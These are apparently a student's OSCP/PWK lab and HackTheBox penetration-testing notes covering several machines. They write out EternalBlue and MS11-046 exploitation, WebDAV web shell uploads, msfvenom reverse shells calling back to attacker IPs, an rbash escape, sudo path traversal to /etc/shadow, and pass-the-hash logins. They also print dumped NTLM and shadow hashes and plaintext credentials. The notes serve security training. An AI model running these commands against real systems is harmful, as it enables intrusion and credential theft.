# A2.PWKLabs

> Imported from `/tmp/opencode/htb_archives/oscp/OSCP Writeups/A2.PWKLabs.pdf`
> Category: `misc`

## Page 1

SMB hack 10.11.1.128
Sunday, July 23, 2017
7:30 PM


Scanned the machine using NMAP SMB-OS-enum script


nmap 10.11.1.128 --script smb-os-discovery.nse -p445,139 -v


map scan report for 10.11.1.218
Host is up (-0.011s latency).

PORT STATE SERVICE
139/tcp open netbios-ssn
445/tcp open microsoft-ds
MAC Address: 00:50:56:B8:64:B9 (VMware)

Host script results:
| smb-os-discovery:
| OS: Windows 7 Professional 7601 Service Pack 1 (Windows 7 Professional 6.1)
| OS CPE: cpe:/o:microsoft:windows_7::sp1:professional
| Computer name: observer
| NetBIOS computer name: OBSERVER\x00
| Domain name: thinc.local
| Forest name: thinc.local
| FQDN: observer.thinc.local
|_ System time: 2013-12-27T23:37:30-08:00


nmap -sS --script=smb-enum-shares 10.11.1.128



nbtscan -f /root/Desktop/fulllistofIP.txt


Result of the nulllinux for scans of the shares same as enum4linux

10.11.1.128: Domain=[DJ] OS=[] Server=[]
  [*] Enumerating shares for 10.11.1.128
          Sharename       Type Comment
          --------- ---- -------
    +      IPC$      IPC        Remote IPC
    +      share      Disk
    +      wwwroot        Disk
    +      ADMIN$         Disk Remote Admin
    +      C$       Disk Default share
    +      Server          Comment
          ---------     -------
          Workgroup           Master

## Page 2

---------     -------

  [*] Enumerating Directory for 10.11.1.128 @ IPC$
    - NT_STATUS_ACCESS_DENIED listing \*

  [*] Enumerating Directory for 10.11.1.128 @ share
    - tree connect failed: NT_STATUS_ACCESS_DENIED

  [*] Enumerating Directory for 10.11.1.128 @ wwwroot
    - tree connect failed: NT_STATUS_ACCESS_DENIED

  [*] Enumerating Directory for 10.11.1.128 @ ADMIN$
    - tree connect failed: NT_STATUS_ACCESS_DENIED

  [*] Enumerating Directory for 10.11.1.128 @ C$
    - tree connect failed: NT_STATUS_ACCESS_DENIED

  [*] Enumerating Directory for 10.11.1.128 @ Server
    - tree connect failed: NT_STATUS_BAD_NETWORK_NAME

  [*] Enumerating users for 10.11.1.128 through querydispinfo:
    * Cannot connect to server. Error was NT_STATUS_INVALID_PARAMETER

  [*] Enumerating users for 10.11.1.128 through enumdomusers:
    * Cannot connect to server. Error was NT_STATUS_INVALID_PARAMETER

  [*] Enumerating users for 10.11.1.128 through Local Security Authority
    [*] SIDS:
       - Failed to Enumerate LSA

  [*] Trying known usernames for 10.11.1.128
    + Cannot connect to server. Error was NT_STATUS_INVALID_PARAMETER
    + Cannot connect to server. Error was NT_STATUS_INVALID_PARAMETER
    + Cannot connect to server. Error was NT_STATUS_INVALID_PARAMETER
    + Cannot connect to server. Error was NT_STATUS_INVALID_PARAMETER
    + Cannot connect to server. Error was NT_STATUS_INVALID_PARAMETER

  [*] Enumerating users by group memebership for 10.11.1.128
    [*] Error with Group: Cannot connect to server. Error was NT_STATUS_INVALID_PARAMETER


The null session failed due to being a window 7 machine but the eternalblue exploit worked:


//nmap scan detected the ms170-10

## Page 3

1.   use exploit/windows/smb/eternalblue_doublepulsar
 2.   options
 3.   Set the required settings
 4.   set PAYLOAD windows/meterpreter/reverse_tcp

 1. Set Lhost <myIP>




The full commands:



netdiscover

## Page 4

msfconsole
use auxiliary/scanner/smb/smb_ms17_010
options
set RHOSTS victim-ip exploit
cd Desktop/
git clone https://github.com/ElevenPaths/Eterna...
cd Eternalblue-Doublepulsar-Metasploit
cp eternalblue_doublepulsar.rb /usr/share/metasploit-
framework/modules/exploits/windows/smb/
reload_all
use exploit/windows/smb/eternalblue_doublepulsar
options
///set the location where you downloaded the DEPOS from
set DOUBLEPULSARPATH /root/Desktop/Eternalblue-Doublepulsar-
Metasploit/deps
set ETERNALBLUEPATH /root/Desktop/Eternalblue-Doublepulsar-
Metasploit/deps
options
set PROCESSINJECT explorer.exe
set RHOST victim-ip
set TARGETARCHITECTURE x86
show targets
set target 8
set PAYLOAD windows/meterpreter/reverse_tcp        ----- but try this as it can
do more exploits : set payload windows/powershell_reverse_tcp
ifconfig
set LHOST your-ip
exploit
getuid
shell

From <https://www.youtube.com/watch?v=wDAkiXxm1gE>




Privilege escalation for windows 7 using MS16-032.PS1 but I cannot get
the script across!!!!

Once I am in :

## Page 5

Sysinfo
Ps



python -m pyftpdlib -p 21 --directory=/root/Desktop -V


So the meterpreter/ by passuac did not work / bypass inject , bypass_pvs
. Non of them work


The eternal blue worked and I got reverse shell and power shell


Trying ppr_flatten_rec failed:

## Page 6

Copy was denied .

Copy file C:\temp

## Page 7

Changing the payload to use explorer.exe instead of "wlms.exe"

## Page 8

So we are going to use the ms16.-032. but the problem is that this machine only has 1 CPU set so
this exploit will not be useable

## Page 9

We will use

The ms16-032 Is the same as :
_secondary_logon_handle_privesc.rb
/usr/share/metasploit-
framework/modules/exploits/windows/local/ms16_032_secondary_logon_handle_privesc.rb

So we get the Script :

We first import it in a module : import-module .\ms16_032
Then we need to run the code : Invoke-MS16-032

//look at the powershell script see what it required to run it!

function Invoke-MS16-032 {
<#
.SYNOPSIS

  PowerShell implementation of MS16-032. The exploit targets all vulnerable
  operating systems that support PowerShell v2+. Credit for the discovery of
  the bug and the logic to exploit it go to James Forshaw (@tiraniddo).

  Targets:

  * Win7-Win10 & 2k8-2k12 <== 32/64 bit!
  * Tested on x32 Win7, x64 Win8, x64 2k12R2


The result of the privilege escalation failing …...must try another method

## Page 10

!




Use post Enumeration on module on MSF to get the version of the applications installed




Novell is installed on the machine with version 2 SP3


    So the use of CVE-2013-3956 has exploited the Novel 2 SP3.

    Load the python script in the c:/python27/ then run it :

## Page 11

C:\Users\Administrator.OBSERVER\Desktop>type proof.txt
 type proof.txt
 bcedf792bb6a2434b34c77411c9d0fea




:\Users>type Administrator.OBSERVER\Desktop\proof.txt
type Administrator.OBSERVER\Desktop\proof.txt
bcedf792bb6a2434b34c77411c9d0fea

root@kali:~/OBSERVER# md5sum proof.txt
4575cae82473c1502017cae6cf2270ee proof.txt
root@kali:~/OBSERVER#




granny
04 July 2018
14:58

## Page 12

Host : 10.10.10.15


80/tcp open http Microsoft IIS httpd 6.0


Server: Microsoft-IIS/6.0
+ Retrieved microsoftofficewebserver header: 5.0_Pub


The tools and commands used :

use auxiliary/scanner/http/http_put


curl -i -X PUT -H “Content-Type: text/plain; charset=utf-8” -d “/root/Downloads/pouya.asp
” http://10.10.10.15/_vti_bin/_vti_adm/puya.asp




Server: Microsoft-IIS/6.0
+ Retrieved microsoftofficewebserver header: 5.0_Pub




curl -i -X PUT -H “Content-Type: text/plain; charset=utf-8” -d “/root/Downloads/pouya.asp”
http://10.10.10.15/_vti_bin/_vti_adm/puya.asp




ms-author-via' found, with contents: MS-FP/4.0,DAV




Retrieved x-aspnet-version header: 1.1.4322

## Page 13

nmap -sV –script http-put –script-args http-put.url=’/cmd.asp’,http-put.file=’/root/Downloads/pouya.asp’
-p 80 10.10.10.15




/root/Downloads/pouya.asp”




//to upload a shell as we know /dev showed in nikto




dav:/> put pouya.asp cmd.txt
Uploading pouya.asp to `/cmd.txt':
Progress: [=============================>] 100.0% of 58221 bytes succeeded.
dav:/> put shell.asp cmd.txt
Uploading shell.asp to `/cmd.txt':
Progress: [=============================>] 100.0% of 38493 bytes succeeded.
dav:/> put shell.asp shell.txt
Uploading shell.asp to `/shell.txt':
Progress: [=============================>] 100.0% of 38493 bytes succeeded.
dav:/> move
The `move' command requires 2 arguments:
 move source... dest : Move resource(s) from source to dest
dav:/> move shell.txt shell.asp
Moving `/shell.txt' to `/shell.asp': succeeded.
dav:/>
dav:/>




copy \\10.10.14.6\ROPNOP\ms11-046.exe




ms11-046.exe

## Page 14

C:\test>net user k8team
net user k8team
User name                k8team
Full Name               k8team
Comment
User's comment
Country code             000 (System Default)
Account active           Yes
Account expires           Never


Password last set         7/4/2018 6:38 PM
Password expires           8/16/2018 5:26 PM
Password changeable             7/4/2018 6:38 PM
Password required          Yes
User may change password              Yes


Workstations allowed            All
Logon script
User profile
Home directory
Last logon              Never


Logon hours allowed         All


Local Group Memberships               *Administrators
Global Group memberships              *None
The command completed successfully.




C:\test>


//root


C:\test>copy \\10.10.14.6\ROPNOP\ms11-046.exe
copy \\10.10.14.6\ROPNOP\ms11-046.exe


    1 file(s) copied.

## Page 15

C:\test>
C:\test>ms11-046.exe
ms11-046.exe
[*] MS11-046 (CVE-2011-1249) x86 exploit
  [*] by Tomislav Paskalev
[*] Identifying OS
  [+] 32-bit
  [-] Unsupported version
    [*] Affected 32-bit operating systems
        [*] Windows XP SP3
        [*] Windows Server 2003 SP2
        [*] Windows Vista SP1
        [*] Windows Vista SP2
        [*] Windows Server 2008
        [*] Windows Server 2008 SP2
        [*] Windows 7
        [*] Windows 7 SP1


C:\test>


C:\test>MS11_46_k8.exe
MS11_46_k8.exe
[>] ms11-046 Exploit
[*] Token system command
[*] command add user k8team k8team
[*] User has been successfully added
[*] Add to Administrators success


C:\test>net users
net users


User accounts for \\GRANNY


-------------------------------------------------------------------------------
Administrator              ASPNET                  Guest
IUSR_GRANPA                  IWAM_GRANPA                     k8team
Lakis                SUPPORT_388945a0
The command completed successfully.

## Page 16

C:\test>net user k8team
net user k8team
User name              k8team
Full Name             k8team
Comment
User's comment
Country code           000 (System Default)
Account active         Yes
Account expires         Never


Password last set       7/4/2018 6:38 PM
Password expires          8/16/2018 5:26 PM
Password changeable          7/4/2018 6:38 PM
Password required         Yes
User may change password           Yes


Workstations allowed         All
Logon script
User profile
Home directory
Last logon          Never


Logon hours allowed        All


Local Group Memberships            *Administrators
Global Group memberships           *None
The command completed successfully.




C:\test>runas /user:k8team CMD.exe
runas /user:k8team CMD.exe
Enter the password for k8team:


C:\test>whoami
whoami
nt authority\network service


C:\test>

## Page 17

C:\test>whoami
whoami
nt authority\network service


C:\test>netusers
netusers
'netusers' is not recognized as an internal or external command,
operable program or batch file.


C:\test>net user k8team
net user k8team
User name              k8team
Full Name             k8team
Comment
User's comment
Country code           000 (System Default)
Account active         Yes
Account expires         Never


Password last set       7/4/2018 6:38 PM
Password expires          8/16/2018 5:26 PM
Password changeable          7/4/2018 6:38 PM
Password required         Yes
User may change password           Yes


Workstations allowed         All
Logon script
User profile
Home directory
Last logon          Never


Logon hours allowed        All


Local Group Memberships            *Administrators
Global Group memberships           *None
The command completed successfully.

## Page 18

C:\test>copy \\10.10.14.6\ROPNOP\ms11-046.exe
copy \\10.10.14.6\ROPNOP\ms11-046.exe


     1 file(s) copied.


C:\test>
C:\test>ms11-046.exe
ms11-046.exe
[*] MS11-046 (CVE-2011-1249) x86 exploit
  [*] by Tomislav Paskalev
[*] Identifying OS
  [+] 32-bit
  [-] Unsupported version
    [*] Affected 32-bit operating systems
      [*] Windows XP SP3
      [*] Windows Server 2003 SP2
      [*] Windows Vista SP1
      [*] Windows Vista SP2
      [*] Windows Server 2008
      [*] Windows Server 2008 SP2
      [*] Windows 7
      [*] Windows 7 SP1


C:\test>


C:\test>MS11_46_k8.exe
MS11_46_k8.exe
[>] ms11-046 Exploit
[*] Token system command
[*] command add user k8team k8team
[*] User has been successfully added
[*] Add to Administrators success


C:\test>net users
net users


User accounts for \\GRANNY


-------------------------------------------------------------------------------

## Page 19

Administrator        ASPNET                Guest
IUSR_GRANPA            IWAM_GRANPA                   k8team
Lakis             SUPPORT_388945a0
The command completed successfully.




C:\test>net user k8team
net user k8team
User name              k8team
Full Name             k8team
Comment
User's comment
Country code           000 (System Default)
Account active         Yes
Account expires         Never


Password last set       7/4/2018 6:38 PM
Password expires          8/16/2018 5:26 PM
Password changeable          7/4/2018 6:38 PM
Password required         Yes
User may change password           Yes


Workstations allowed         All
Logon script
User profile
Home directory
Last logon           Never


Logon hours allowed        All


Local Group Memberships            *Administrators
Global Group memberships           *None
The command completed successfully.




C:\test>runas /user:k8team CMD.exe
runas /user:k8team CMD.exe
Enter the password for k8team:

## Page 20

C:\test>whoami
whoami
nt authority\network service


C:\test>


C:\test>whoami
whoami
nt authority\network service


C:\test>netusers
netusers
'netusers' is not recognized as an internal or external command,
operable program or batch file.


C:\test>net user k8team
net user k8team
User name              k8team
Full Name             k8team
Comment
User's comment
Country code           000 (System Default)
Account active         Yes
Account expires         Never


Password last set       7/4/2018 6:38 PM
Password expires          8/16/2018 5:26 PM
Password changeable          7/4/2018 6:38 PM
Password required         Yes
User may change password           Yes


Workstations allowed         All
Logon script
User profile
Home directory
Last logon          Never


Logon hours allowed        All

## Page 21

Local Group Memberships           *Administrators
Global Group memberships          *None
The command completed successfully.




so we need to pivot




copy \\10.10.14.6\ROPNOP\plink.exe

ms14-070
>


msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.10.14.13 LPORT=5558
-f asp > shell.asp

From <https://netsec.ws/?p=331>




olympus
03 July 2018
10:43


: 62333 closed ports, 3199 filtered ports
Reason: 62333 resets, 3190 no-responses and 9 host-unreaches
Some closed ports may be reported as filtered due to --defeat-rst-ratelimit
PORT     STATE SERVICE REASON             VERSION
53/tcp open domain syn-ack ttl 62 ISC BIND Bind
| dns-nsid:
|_ bind.version: Bind
80/tcp open http syn-ack ttl 62 Apache httpd
|_http-favicon: Unknown favicon MD5: 399EAE2564C19BD20E855CDB3C0C9D1B
| http-methods:
|_ Supported Methods: GET HEAD POST OPTIONS
|_http-server-header: Apache
|_http-title: Crete island - Olympus HTB
2222/tcp open ssh        syn-ack ttl 62 (protocol 2.0)
| fingerprint-strings:

## Page 22

| NULL:
|_ SSH-2.0-City of olympia
| ssh-hostkey:
| 2048 f2:ba:db:06:95:00:ec:05:81:b0:93:60:32:fd:9e:00 (RSA)
| ssh-rsa
AAAAB3NzaC1yc2EAAAADAQABAAABAQCohNsiG9F7o0LDtwsBg/e+/wmnvepC5grY6lbmsSPVpFgEck
WVAqzxk14cLSrD2FUWL3K1YXN/aA9CVE3lZXZAS+NLArEcX3qCUwLV1Oz0Foypq0xMmE8jla7YhHGn5
ejxPSLwOZv7UezC5kWpGHQBlM/6FIFnUgH000vDg+88mdUL5bibA1DZbV6HWS3DvP2nW4UAv7opOJ
acwkh/hdU+NZ9Ztn5ifrjsHBb9plFAUY3DoqDNhZ/3D70oyBmzT12/alBL/gpFQC6hHZkf4ljHA8He0IdN3
kohX1Fwt/dppYRTbfMsPDFgRxJ07c8uknEax71PQaSgL9VqOZ+BfOLD
| 256 79:90:c0:3d:43:6c:8d:72:19:60:45:3c:f8:99:14:bb (ECDSA)
| ecdsa-sha2-nistp256
AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBGT58ZASVhHjRcHlNFWjmC7p0m
f9hcGv7L970l+lT/X9INrsBpOpduOaf93G4L4LMNuDNzhMFIFAFFQS6JL5uwA=
| 256 f8:5b:2e:32:95:03:12:a3:3b:40:c5:11:27:ca:71:52 (EdDSA)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIHovT0TzbV0tvldAQEx/5i+4kFYDBVFbVF/6q1SuAJ5O
1 service unrecognized despite returning data. If you know the service/version, please submit the
following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
SF-Port2222-TCP:V=7.60%I=7%D=7/3%Time=5B3B449B%P=x86_64-pc-linux-gnu%r(NUL
SF:L,29,"SSH-2\.0-City\x20of\x20olympia\x20\x20\x20\x20\x20\x20\x20\x20\x2
SF:0\x20\x20\x20\x20\x20\x20\x20\r\n");


NSE: Script Post-scanning.
NSE: Starting runlevel 1 (of 2) scan.
Initiating NSE at 10:40
Completed NSE at 10:40, 0.02s elapsed
NSE: Starting runlevel 2 (of 2) scan.
Initiating NSE at 10:40
Completed NSE at 10:40, 0.00s elapsed
Read data files from: /usr/bin/../share/nmap
Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 115.85 seconds
      Raw packets sent: 85012 (3.741MB) | Rcvd: 76505 (3.134MB)
root@kali:~/Downloads#

Look at the nikto out put very carefully! Line by line for the future!!

The xdebug is vuln we can get it using metasploit

## Page 23

Solidstate
27 June 2018
16:58


Start with 25 -- the apache is not james but the pop and 25 is .


so after login in to the admin section port 4555


quit                      close connection
listusers
Existing accounts 6
user: james
user: ../../../../../../../../etc/bash_completion.d
user: thomas
user: john
user: mindy
user: mailadmin




e: Tue, 22 Aug 2017 13:17:28 -0400 (EDT)
From: mailadmin@localhost
Subject: Your Access


Dear Mindy,




Here are your ssh credentials to access the system. Remember to reset your password after your
first login.
Your access is restricted at the moment, feel free to ask your supervisor to add any commands you
need to your path.


username: mindy
pass: P@55W0rd1!2@


Respectfully,
James

## Page 24

The use of the opt/tmp.py was used to gain priv elscation , after running linux privi checker
The use of that enabled me to see the WWW which I entered the "nc " connection back to my self
and it worked and it ran it as root.




so after login managed to get rbash and i could not change the path as it was read only so i used the
"-t" option to inject commands to the ssh session from before connecting into it


//rbash
mindy@solidstate:~$ export -p
declare -x DBUS_SESSION_BUS_ADDRESS="unix:path=/run/user/1001/bus"

## Page 25

declare -x HOME="/home/mindy"
declare -x LANG="en_US.UTF-8"
declare -x LOGNAME="mindy"
declare -x MAIL="/var/mail/mindy"
declare -x OLDPWD
declare -rx PATH="/home/mindy/bin"
declare -x PWD="/home/mindy"
declare -rx SHELL="/bin/rbash"
declare -x SHLVL="1"
declare -x SSH_CLIENT="10.10.14.7 52652 22"
declare -x SSH_CONNECTION="10.10.14.7 52652 10.10.10.51 22"
declare -x SSH_TTY="/dev/pts/0"
declare -x TERM="xterm-256color"
declare -x USER="mindy"
declare -x XDG_RUNTIME_DIR="/run/user/1001"
declare -x XDG_SESSION_ID="1198"
mindy@solidstate:~$ set PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
mindy@solidstate:~$ cd
-rbash: cd: restricted
mindy@solidstate:~$ set SHELL=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
mindy@solidstate:~$ echo $SHELL
/bin/rbash
mindy@solidstate:~$ export PATH=/bin:/usr/bin:$PATH
-rbash: PATH: readonly variable
mindy@solidstate:~$ export SHELL=/bin/sh
-rbash: SHELL: readonly variable
mindy@solidstate:~$ echo $SHELL
/bin/rbash




//escaping from the rbash


ssh mindy@10.10.10.51 -t "bash --noprofile"
mindy@10.10.10.51's password:
${debian_chroot:+($debian_chroot)}mindy@solidstate:~$
${debian_chroot:+($debian_chroot)}mindy@solidstate:~$ ls

## Page 26

//privilege escalting




so we know that the james 2.3.2 is vuln as hell.
1) we mneed to get a list of the users so we use : /usr/bin/smtp-user-enum


Nmap scan report for 10.10.10.51
Not shown: 65506 closed ports
PORT     STATE SERVICE        VERSION
22/tcp open      ssh        OpenSSH 7.4p1 Debian 10+deb9u1 (protocol 2.0)
| ssh-hostkey:
| 2048 77:00:84:f5:78:b9:c7:d3:54:cf:71:2e:0d:52:6d:8b (RSA)
| 256 78:b8:3a:f6:60:19:06:91:f5:53:92:1d:3f:48:ed:53 (ECDSA)
|_ 256 e4:45:e9:ed:07:4d:73:69:43:5a:12:70:9d:c4:af:76 (EdDSA)
25/tcp open      smtp        JAMES smtpd 2.3.2
|_smtp-commands: solidstate Hello nmap.scanme.org (10.10.14.7 [10.10.14.7]),
80/tcp open      http       Apache httpd 2.4.25 ((Debian))
|_http-server-header: Apache/2.4.25 (Debian)
|_http-title: Home - Solid State Security
110/tcp open      pop3       JAMES pop3d 2.3.2
119/tcp open      nntp       JAMES nntpd (posting ok)
4245/tcp filtered vrml-multi-use
4421/tcp filtered scaleft
4555/tcp open      james-admin JAMES Remote Admin 2.3.2
4577/tcp filtered unknown
4657/tcp filtered unknown
7379/tcp filtered unknown




28 June 2018
12:56

## Page 27

skywalk
05 June 2018
18:15




| email            | password        |
+----+---------------------+--------------+
| 1 | john@skytech.com | hereisjohn |
| 2 | sara@skytech.com | ihatethisjob |
| 3 | william@skytech.com |              |
+----+---------------------+--------------+




SELECT * FROM login;




So when we try su sara or william, only sara's account with the given password there works. The
other users do not work. I have tried to run multiple linux privieldge esclation but they have failed. I

## Page 28

have tried to use one and it worked the one called linenum.sh . Within the scan I have noticed the
below :



[+] We can sudo without supplying a password!
Matching Defaults entries for sara on this host:
  env_reset, mail_badpass,
  secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin


User sara may run the following commands on this host:
  (root) NOPASSWD: /bin/cat /accounts/*, (root) /bin/ls /accounts/*

This means we can run anything as root using sudo for the /bin/cat accounts/ and /bin/ls.

The problem is that we cannot write to the accounts folder but we can use the other commands,
I have tried to use sudo for cat and ls but they both wanted password and failed

Looking ..

So it means anything within the * can be run without sudo ..
So


So the above displayed

"accounts/*" this means we can do directory traversal .

So we can use the "*" to pass directories to it

## Page 29

sara@SkyTower:/home$ sudo cat /accounts/../etc/shadow
root:$6$rKYhh57q$AVs1wNVSbE5K.IU1Wp9l7Ndg3iPlB7yczctQD6OL9fBZir2ppGDA6v0Vx17xjg.b3zu6
mkAVpEN2BuG3wvS2l/:16241:0:99999:7:::
daemon:*:16241:0:99999:7:::
bin:*:16241:0:99999:7:::
sys:*:16241:0:99999:7:::
gnats:*:16241:0:99999:7:::
nobody:*:16241:0:99999:7:::
libuuid:!:16241:0:99999:7:::
sshd:*:16241:0:99999:7:::

## Page 30

mysql:!:16241:0:99999:7:::
john:$6$a39powbs$ditVKZ1waa6vJEh3BG1d5jLv/uADKcl.r1kcA.XKyhNfJoiDhSdwmSZel3V5cZ/S6ec3
wd8rdNA2dOznTXhl0/:16198:0:99999:7:::
sara:$6$2PvpHNG0$hbaMRd5fZhWMDHyyhGHINSy.qBHnvP4QW1k9RSwv.pQM6SoZey53C7S7aF626
3ae6qx5TwVA6sahf5tebUqvY1:16198:0:99999:7:::
william:$6$c3VykdoT$qRUKl1e77skTm0sLHavRSp8mUJfMIPrJBovrXC8o9GY8/P7gpasSbvtqA0rn9.Hyx
jKhSVji8/CzHNFLit3GU1:16241:0:99999:7:::
sara@SkyTower:/home$
sara@SkyTower:/home$ sudo ls /accounts/../root/
flag.txt
sara@SkyTower:/home$ sudo cat /accounts/../root/flag.txt
Congratz, have a cold one to celebrate!
root password is theskytower
sara@SkyTower:/home$ hostname
SkyTower




10.11.1.220 - MASTER
22 May 2018
15:40


Nmap showed SMB ports are open after running NMAp smb vuln checker it was detected that the
machine is vulner to MS17-010 enternal blue as in running SMBv1

root@kali:~/Documents/252# nmap -A -O 10.11.1.220


Starting Nmap 7.60 ( https://nmap.org ) at 2018-05-22 15:40 BST
Nmap scan report for 10.11.1.220
Host is up (0.19s latency).
Not shown: 980 closed ports
PORT       STATE SERVICE      VERSION
21/tcp open ftp            FileZilla ftpd 0.9.34 beta
| ftp-syst:
|_ SYST: UNIX emulated by FileZilla
53/tcp open domain            Microsoft DNS 6.1.7601
| dns-nsid:
|_ bind.version: Microsoft DNS 6.1.7601 (1DB1446A)
88/tcp open kerberos-sec Microsoft Windows Kerberos (server time: 2013-12-28 07:37:21Z)
135/tcp open msrpc            Microsoft Windows RPC

## Page 31

139/tcp open netbios-ssn Microsoft Windows netbios-ssn
389/tcp open ldap        Microsoft Windows Active Directory LDAP (Domain: thinc.local, Site:
Default-First-Site-Name)
445/tcp open microsoft-ds Windows Server 2008 R2 Standard 7601 Service Pack 1 microsoft-ds
(workgroup: THINC)
464/tcp open kpasswd5?
593/tcp open ncacn_http Microsoft Windows RPC over HTTP 1.0
636/tcp open tcpwrapped
3268/tcp open ldap       Microsoft Windows Active Directory LDAP (Domain: thinc.local, Site:
Default-First-Site-Name)
3269/tcp open tcpwrapped
3389/tcp open ms-wbt-server Microsoft Terminal Service
| ssl-cert: Subject: commonName=master.thinc.local
| Not valid before: 2013-12-27T07:37:00
|_Not valid after: 2014-06-28T07:37:00
|_ssl-date: 2013-12-28T07:37:36+00:00; -4y145d07h04m46s from scanner time.
49152/tcp open msrpc       Microsoft Windows RPC
49153/tcp open msrpc       Microsoft Windows RPC
49154/tcp open msrpc       Microsoft Windows RPC
49155/tcp open msrpc       Microsoft Windows RPC
49157/tcp open ncacn_http Microsoft Windows RPC over HTTP 1.0
49158/tcp open msrpc       Microsoft Windows RPC
49175/tcp open msrpc       Microsoft Windows RPC
MAC Address: 00:50:56:89:30:4E (VMware)
No exact OS matches for host (If you know what OS is running on it, see https://nmap.org/submit/ ).
TCP/IP fingerprint:
OS:SCAN(V=7.60%E=4%D=5/22%OT=21%CT=1%CU=36433%PV=Y%DS=1%DC=D%G=Y%M=005056%T
OS:M=5B042CC6%P=x86_64-pc-linux-gnu)SEQ(SP=107%GCD=1%ISR=10D%TI=I%II=I%SS=S
OS:%TS=7)SEQ(SP=107%GCD=1%ISR=10D%TI=I%TS=7)OPS(O1=M529NW8ST11%O2=M529NW8ST
OS:11%O3=M529NW8NNT11%O4=M529NW8ST11%O5=M529NW8ST11%O6=M529ST11)WIN(W1=2
000
OS:%W2=2000%W3=2000%W4=2000%W5=2000%W6=2000)ECN(R=Y%DF=Y%T=80%W=2000%O=M
529
OS:NW8NNS%CC=N%Q=)T1(R=Y%DF=Y%T=80%S=O%A=S+%F=AS%RD=0%Q=)T2(R=N)T3(R=N)T4(R
OS:=N)T5(R=Y%DF=Y%T=80%W=0%S=Z%A=S+%F=AR%O=%RD=0%Q=)T6(R=N)T7(R=N)U1(R=Y%DF
OS:=N%T=80%IPL=164%UN=0%RIPL=G%RID=G%RIPCK=G%RUCK=G%RUD=G)IE(R=Y%DFI=N%T=80
OS:%CD=Z)


Network Distance: 1 hop

## Page 32

Service Info: Host: MASTER; OS: Windows; CPE: cpe:/o:microsoft:windows


Host script results:
|_clock-skew: mean: -1606d07h04m46s, deviation: 0s, median: -1606d07h04m46s
|_nbstat: NetBIOS name: MASTER, NetBIOS user: <unknown>, NetBIOS MAC: 00:50:56:89:30:4e
(VMware)
| smb-os-discovery:
| OS: Windows Server 2008 R2 Standard 7601 Service Pack 1 (Windows Server 2008 R2 Standard
6.1)
| OS CPE: cpe:/o:microsoft:windows_server_2008::sp1
| Computer name: master
| NetBIOS computer name: MASTER\x00
| Domain name: thinc.local
| Forest name: thinc.local
| FQDN: master.thinc.local
|_ System time: 2013-12-27T23:37:35-08:00
| smb-security-mode:
| account_used: guest
| authentication_level: user
| challenge_response: supported
|_ message_signing: required
| smb2-security-mode:
| 2.02:
|_ Message signing enabled and required
| smb2-time:
| date: 2013-12-28 07:37:35
|_ start_date: 2014-01-14 08:30:54




//Nmap showing MASTER being vuln to smb

## Page 33

After searching I came across Eternal blue the module existed in metasploit.

## Page 34

The exploit gave me Root no need for privilege escalation.

type proof.txt
e3622ae818a19d0648d60092afa46822

## Page 35

Grabbing the hashes



Administrator:500:aad3b435b51404eeaad3b435b51404ee:0598acedc0122622ad85afc9e66d329e
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:bca55919186bf4443840164612ce9f77
kevin:1106:aad3b435b51404eeaad3b435b51404ee:aef3d57f355a02297fc386630a01449e
robert:1110:aad3b435b51404eeaad3b435b51404ee:0d3f32016ee8a42ba768d558875d57e5

## Page 36

MASTER$:1000:aad3b435b51404eeaad3b435b51404ee:e92acc3528ba4fac12ac0beed5f1711b
SLAVE$:1103:aad3b435b51404eeaad3b435b51404ee:789cf984d53d9616fca933d37e974209
OBSERVER$:1111:aad3b435b51404eeaad3b435b51404ee:d60552ce7c9dc4fabdf0ba4e5fc46f69



Use psexec against the hash above against the observer and the slave

https://www.offensive-security.com/metasploit-unleashed/psexec-pass-hash/



pth-winexe -U admin/hash:has //192.168.0.101 cmd


xfreerdp /u:admin /d:win7 /pth:hash:hash /v:192.168.1.101

https://www.toshellandback.com/2017/02/11/psexec/




//pass the hash observer


xfreerdp /u:Administrator /d:win7
/pth:aad3b435b51404eeaad3b435b51404ee:0598acedc0122622ad85afc9e66d329e /v:10.11.1.218




has SMB on


//pass the hash slave




xfreerdp /u:Administrator /d:win7
/pth:aad3b435b51404eeaad3b435b51404ee:0598acedc0122622ad85afc9e66d329e /v:10.11.1.221




10.11.1.209
23 May 2018
14:01


The Nmap results of the machine showed Apache Tomcat running on 8080.

## Page 37

http://10.11.1.209:8080/manager/serverinfo




https://github.com/psmiraglia/ctf/blob/master/kevgir/001-tomcat.md

After running Dirb to find possible directories noticed this :

http://10.11.1.209:8080/manager/serverinfo

## Page 38

Which required a password which was easily brute forced using metasploit
module tomcat_mgr_login

The username : tomcat password : tomcat

## Page 39

After login there is a upload function to upload WAR files. The upload function
only accept "WAR" file type. The use of burp suit was used to intercept the
traffic and change the file format from shell.php;.war -- > shell.php but it
would do server side checking and not permit the file upload.

After some googling I managed to find a metasploit module called "tomecat
_mgr_upload"
Which got me root, however I did want to try another method.

## Page 40

I used msfvenom to create a java reverse shell but within the java there is a file
which is used to execute it!
msfvenom -p java/jsp_shell_reverse_tcp LHOST=10.10.14.7 LPORT=1337 -f war
> shell.war


Jar -vxf <shellnee.war>

Then we browsed to the location of the jar file

## Page 41

WE can see that the shell connected back and we were root and grabbed the
proof

## Page 42

https://netsec.ws/?p=331
http://securitypadawan.blogspot.co.uk/2011/11/attacking-metasploitable-
tomcat-this-is.html




jerry
02 July 2018
17:10


The host is running tom cat . Remmeber it is always username :tomcat



Some closed ports may be reported as filtered due to --defeat-rst-ratelimit
PORT    STATE SERVICE REASON         VERSION




8080/tcp open http syn-ack ttl 127 Apache Tomcat/Coyote JSP engine 1.1
|_http-favicon: Apache Tomcat
| http-methods:
|_ Supported Methods: GET HEAD POST OPTIONS

## Page 43

|_http-open-proxy: Proxy might be redirecting requests
|_http-server-header: Apache-Coyote/1.1
|_http-title: Apache Tomcat/7.0.88




GET /manager/html HTTP/1.1
